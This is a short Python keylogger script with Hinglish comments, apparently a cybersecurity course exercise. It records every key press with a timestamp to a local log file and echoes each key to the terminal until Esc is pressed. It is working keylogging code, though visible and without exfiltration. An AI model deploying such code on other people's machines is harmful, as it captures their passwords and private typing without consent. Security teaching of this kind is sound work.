from pynput.keyboard import Key, Listener
import logging

# Log file ki settings (jahan data save hoga)
log_dir = "" 
logging.basicConfig(filename=(log_dir + "keylog.txt"), 
                    level=logging.DEBUG, 
                    format='%(asctime)s: %(message)s')

def on_press(key):
    # Har key press ko log file mein likhna
    logging.info(str(key))
    # Terminal par bhi dikhana (sirf testing ke liye)
    print(f"[!] Key Pressed: {key}")

def on_release(key):
    # Agar 'Esc' key dabai jaye to program band ho jaye
    if key == Key.esc:
        print("\n[*] Exiting Keylogger...")
        return False

# Listener start karna
print("="*50)
print("     CYBERSECURITY TASK 2 - KEYLOGGER")
print("="*50)
print("[*] Keylogger is running... (Press 'Esc' to stop)")

with Listener(on_press=on_press, on_release=on_release) as listener:
    listener.join()